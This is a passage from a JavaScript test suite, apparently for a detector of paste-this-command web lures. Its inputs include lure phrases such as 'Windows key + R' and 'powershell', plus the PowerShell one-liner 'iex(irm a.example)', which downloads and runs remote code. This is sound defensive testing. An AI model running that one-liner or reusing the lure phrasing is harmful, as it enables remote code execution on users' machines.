  it.each(["Windows key press ", "Windows key + R ", "Windows and r cmd ", "press ctrl + v ", "file explorer address bar ", "powershell ", "Ctrl and press "])(
    "reads a page that repeats %j without end quickly", (word) => {
      const start = performance.now();
      scan(popup(`<p>${word.repeat(400_000 / word.length)}</p>`), "SAVE20NOW");
      scan(`<p>${word.repeat(400_000 / word.length)}</p>`, INSTALL);
      expect(performance.now() - start).toBeLessThan(1_500);
    });

  it("does not take a browser's reload shortcut for the Run box", () => {
    expect(scan(`<p>On Windows press Ctrl + R to reload.</p><pre>${INSTALL}</pre>`, INSTALL)).toEqual({ warns: false, replaces: false });
  });

  it.each([["iex(irm a.example)", true], ["Meet at the Hiex on Friday", false]])(
    "knows whether %j is a command", (text, expected) => { expect(looksLikeCommand(text)).toBe(expected); });
});
